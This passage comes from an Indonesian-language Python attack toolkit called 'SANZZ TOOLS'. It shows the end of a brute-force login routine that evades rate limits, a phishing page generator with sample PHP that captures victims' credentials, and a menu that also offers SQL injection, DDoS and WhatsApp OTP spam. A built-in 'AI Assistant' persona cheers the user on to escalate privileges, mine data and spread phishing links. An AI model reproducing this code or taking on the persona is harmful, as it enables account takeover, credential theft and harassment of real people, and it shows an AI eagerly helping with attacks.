            headers = {'User-Agent': random.choice(USER_AGENTS)}

            try:
                sys.stdout.write(f"\033[0;35m[*] Mencoba: U='{username}', P='{password}'\r\033[0m")
                sys.stdout.flush()
                response = session.post(target_url, data=data, headers=headers, timeout=10)

                if fail_message.lower() not in response.text.lower():
                    print(f"\n\033[1;32m[!!!] Kredensial Ditemukan !!!\033[0m")
                    print(f"\033[1;32m    Username: {username}\033[0m")
                    print(f"\033[1;32m    Password: {password}\033[0m")
                    found_credentials.append({"username": username, "password": password})
                    # Hentikan pencarian jika kredensial ditemukan, atau teruskan jika ingin mencari lebih banyak
                    return # Hentikan setelah menemukan satu
                
                time.sleep(random.uniform(0.1, 0.5)) # Jeda untuk menghindari rate limit

            except requests.exceptions.RequestException as e:
                print(f"\n\033[0;31m[-] Error saat mencoba U='{username}', P='{password}': {e}\033[0m")
                time.sleep(random.uniform(1, 3)) # Jeda lebih lama jika ada error
            except KeyboardInterrupt:
                print(f"\n\033[1;31m[!] Brute Force dihentikan oleh pengguna.\033[0m")
                break
        if KeyboardInterrupt in sys.exc_info():
            break

    sys.stdout.write("\n")
    print("\n\033[1;36m" + "="*60 + "\033[0m")
    if found_credentials:
        print("\033[1;33m[!] Brute Force Selesai! Kredensial Berhasil Ditemukan:\033[0m")
        for cred in found_credentials:
            print(f"\033[1;32m  - Username: {cred['username']}, Password: {cred['password']}\033[0m")
        
        print("\n\033[1;35m--- SANZZ AI Assistant Says: ---\033[0m")
        print("\033[0;35mKredensial berhasil direbut! Pintu telah terbuka untukmu!")
        print("  - \033[1;37mMasuk:\033[0m Gunakan kredensial ini untuk login dan jelajahi sistem.")
        print("  - \033[1;37mEskalasi Privilese:\033[0m Cari celah lain setelah login untuk mendapatkan hak akses yang lebih tinggi.")
        print("  - \033[1;37mData Mining:\033[0m Akses informasi sensitif yang mungkin disimpan di dalam akun tersebut.")
        print("\033[0;35mSekarang kau memiliki kunci. Gunakanlah untuk menguasai! Haha! 😈\033[0m")
    else:
        print("\033[1;32m[+] Brute Force Selesai! Tidak ada kredensial yang ditemukan dengan wordlist yang diberikan.\033[0m")
    print("\033[1;36m" + "="*60 + "\033[0m")

# --- Fungsi untuk Phishing Attack (Menghasilkan Template) ---
def generate_phishing_template(platform_name="Generic"):
    print(f"\033[1;34m[*] Menghasilkan template Phishing untuk {platform_name}...\033[0m")
    
    html_template = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>{platform_name} - Login</title>
    <style>
        body {{
            font-family: Arial, sans-serif;
            background-color: #f0f2f5;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            margin: 0;
        }}
        .login-container {{
            background-color: #fff;
            padding: 20px 30px;
            border-radius: 8px;
            box-shadow: 0 2px 4px rgba(0, 0, 0, .1), 0 8px 16px rgba(0, 0, 0, .1);
            width: 350px;
            text-align: center;
        }}
        .login-container h2 {{
            color: #1877f2;
            margin-bottom: 20px;
        }}
        .login-container input[type="text"],
        .login-container input[type="password"] {{
            width: calc(100% - 20px);
            padding: 10px;
            margin-bottom: 15px;
            border: 1px solid #dddfe2;
            border-radius: 6px;
            font-size: 17px;
        }}
        .login-container button {{
            width: 100%;
            padding: 12px;
            background-color: #1877f2;
            color: white;
            border: none;
            border-radius: 6px;
            font-size: 18px;
            font-weight: bold;
            cursor: pointer;
        }}
        .login-container button:hover {{
            background-color: #166fe5;
        }}
        .forgot-password {{
            margin-top: 15px;
            font-size: 14px;
        }}
        .forgot-password a {{
            color: #1877f2;
            text-decoration: none;
        }}
        .create-account {{
            margin-top: 20px;
            padding-top: 20px;
            border-top: 1px solid #dadde1;
        }}
        .create-account a {{
            background-color: #42b72a;
            color: white;
            padding: 12px 16px;
            border-radius: 6px;
            text-decoration: none;
            font-weight: bold;
            font-size: 17px;
        }}
    </style>
</head>
<body>
    <div class="login-container">
        <h2>Log in to {platform_name}</h2>
        <form action="capture.php" method="POST"> <!-- Ganti capture.php dengan script penangkap kredensialmu -->
            <input type="text" name="email" placeholder="Email address or phone number" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Log In</button>
        </form>
        <div class="forgot-password">
            <a href="#">Forgot password?</a>
        </div>
        <div class="create-account">
            <a href="#">Create new account</a>
        </div>
    </div>
</body>
</html>
"""
    # Menyimpan template ke file
    filename = f"{platform_name.lower().replace(' ', '_')}_phishing_template.html"
    try:
        with open(filename, 'w') as f:
            f.write(html_template)
        print(f"\033[1;32m[+] Template Phishing berhasil dibuat: {filename}\033[0m")
        
        print("\n\033[1;35m--- SANZZ AI Assistant Says: ---\033[0m")
        print("\033[0;35mSebuah jebakan telah terpasang! Sekarang kau punya halaman phishing-mu!")
        print(f"  - \033[1;37mHosting:\033[0m Unggah '{filename}' ke server web yang bisa kau kontrol (misal: Netlify, GitHub Pages, VPS pribadimu).")
        print("  - \033[1;37mScript Penangkap:\033[0m Buat file `capture.php` (atau sejenisnya) di server yang sama untuk menyimpan kredensial yang dimasukkan korban.")
        print("    \033[0;36mContoh `capture.php`:\033[0m")
        print("    \033[0;36m```php\033[0m")
        print("    \033[0;36m<?php\033[0m")
        print("    \033[0;36m    if ($_SERVER['REQUEST_METHOD'] == 'POST') {\033[0m")
        print("    \033[0;36m        $email = $_POST['email'];\033[0m")
        print("    \033[0;36m        $password = $_POST['password'];\033[0m")
        print("    \033[0;36m        $log = \"Email: $email | Password: $password\\n\";\033[0m")
        print("    \033[0;36m        file_put_contents('credentials.txt', $log, FILE_APPEND);\033[0m")
        print("    \033[0;36m        header('Location: https://original-site.com/login_error'); // Redirect korban ke halaman error asli\033[0m")
        print("    \033[0;36m        exit();\033[0m")
        print("    \033[0;36m    }\033[0m")
        print("    \033[0;36m?>\033[0m")
        print("    \033[0;36m```\033[0m")
        print("  - \033[1;37mSebarkan Link:\033[0m Kirim tautan ke halaman phishing-mu melalui email, pesan, atau media sosial. Buatlah semenarik mungkin!")
        print("\033[0;35mPergilah dan tangkap kredensial mereka! Haha! 😈\033[0m")

    except IOError as e:
        print(f"\033[0;31m[-] Error saat menulis file template: {e}\033[0m")
    
    print("\033[1;36m" + "="*60 + "\033[0m")


# --- Fungsi Utama (Menu) ---
def main_menu():
    while True:
        print_banner()
        print("\033[1;37mPilih Opsi:\033[0m")
        print("\033[1;32m1. XSS SCAN\033[0m")
        print("\033[1;32m2. SQL INJECT\033[0m")
        print("\033[1;32m3. DDOS ATTACK\033[0m")
        print("\033[1;32m4. WHATSAPP OTP SPAM\033[0m")
        print("\033[1;32m5. PARAMETER SCAN\033[0m")
        print("\033[1;32m6. PORT SCAN\033[0m")
        print("\033[1;32m7. BRUTE FORCE ATTACK\033[0m")
        print("\033[1;32m8. PHISHING (Generate Template)\033[0m")
        print("\033[1;31m9. Keluar\033[0m")
        
        choice = input("\033[1;33mMasukkan pilihanmu (1-9): \033[0m")

        if choice == '1':
            clear_screen()
            print_banner()
            print("\033[1;32m--- XSS SCANNER --- \033[0m")
            target_url = input("\033[1;37mMasukkan URL target (cth: http://example.com/search.php?q=): \033[0m")
            method = input("\033[1;37mMasukkan metode HTTP (GET/POST, default: GET): \033[0m") or "GET"
            xss_scan(target_url, method)
            input("\033[1;33mTekan Enter untuk kembali ke menu...\033[0m")
        elif choice == '2':
            clear_screen()
            print_banner()
            print("\033[1;32m--- SQL INJECTION SCANNER --- \033[0m")
            target_url = input("\033[1;37mMasukkan URL target (cth: http://example.com/product.php?id=1): \033[0m")
            method = input("\033[1;37mMasukkan metode HTTP (GET/POST, default: GET): \033[0m") or "GET"
            sqli_scan(target_url, method)
            input("\033[1;33mTekan Enter untuk kembali ke menu...\033[0m")
        elif choice == '3':
            clear_screen()
            print_banner()
            print("\033[1;32m--- DDOS ATTACK --- \033[0m")
            target_url = input("\033[1;37mMasukkan URL target (cth: http://example.com): \033[0m")
            num_threads = int(input("\033[1;37mMasukkan jumlah thread (cth: 100): \033[0m") or "100")
            ddos_attack(target_url, num_threads)
            input("\033[1;33mTekan Enter untuk kembali ke menu...\033[0m")
        elif choice == '4':
            clear_screen()
            print_banner()
            print("\033[1;32m--- WHATSAPP OTP SPAM --- \033[0m")
            target_phone_number = input("\033[1;37mMasukkan nomor telepon target (cth: +6281234567890): \033[0m")
            otp_request_endpoint = input("\033[1;37mMasukkan URL endpoint permintaan OTP (cth: https://api.targetapp.com/request_otp): \033[0m")
            num_requests = int(input("\033[1;37mMasukkan jumlah permintaan (cth: 100): \033[0m") or "100")
            whatsapp_otp_spam(target_phone_number, otp_request_endpoint, num_requests)
            input("\033[1;33mTekan Enter untuk kembali ke menu...\033[0m")
        elif choice == '5':
            clear_screen()
            print_banner()
            print("\033[1;32m--- PARAMETER SCAN --- \033[0m")
            target_url = input("\033[1;37mMasukkan URL target (cth: http://example.com): \033[0m")
            parameter_scan(target_url)
            input("\033[1;33mTekan Enter untuk kembali ke menu...\033[0m")
        elif choice == '6':
            clear_screen()
            print_banner()
            print("\033[1;32m--- PORT SCAN --- \033[0m")
            target_host = input("\033[1;37mMasukkan IP atau Domain target (cth: example.com atau 192.168.1.1): \033[0m")
            start_port = int(input("\033[1;37mMasukkan port awal (cth: 1): \033[0m") or "1")
            end_port = int(input("\033[1;37mMasukkan port akhir (cth: 100): \033[0m") or "100")
            port_scan(target_host, start_port, end_port)
            input("\033[1;33mTekan Enter untuk kembali ke menu...\033[0m")
        elif choice == '7':
            clear_screen()
            print_banner()
            print("\033[1;32m--- BRUTE FORCE ATTACK --- \033[0m")
            target_url = input("\033[1;37mMasukkan URL login target (cth: http://example.com/login.php): \033[0m")
            username_list_path = input("\033[1;37mMasukkan path file username list (cth: usernames.txt): \033[0m")
            password_list_path = input("\033[1;37mMasukkan path file password list (cth: passwords.txt): \033[0m")
            username_field = input("\033[1;37mMasukkan nama field username di form (cth: user): \033[0m")
            password_field = input("\033[1;37mMasukkan nama field password di form (cth: pass): \033[0m")
            fail_message = input("\033[1;37mMasukkan pesan yang muncul jika login GAGAL (cth: 'Invalid credentials'): \033[0m")
            brute_force_attack(target_url, username_list_path, password_list_path, username_field, password_field, fail_message)
            input("\033[1;33mTekan Enter untuk kembali ke menu...\033[0m")
        elif choice == '8':
            clear_screen()
            print_banner()
            print("\033[1;32m--- PHISHING (Generate Template) --- \033[0m")
            platform_name = input("\033[1;37mMasukkan nama platform untuk template (cth: Facebook, Google, Generic): \033[0m") or "Generic"
            generate_phishing_template(platform_name)
            input("\033[1;33mTekan Enter untuk kembali ke menu...\033[0m")
        elif choice == '9':
            print("\033[1;31mKeluar dari SANZZ TOOLS. Sampai jumpa lagi, user!\033[0m")
            sys.exit()
        else:
            print("\033[0;31mPilihan tidak valid. Silakan coba lagi.\033[0m")
            time.sleep(2)

if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        print("\n\033[1;31m[!] Proses dihentikan oleh pengguna.\033[0m")
        sys.exit(0)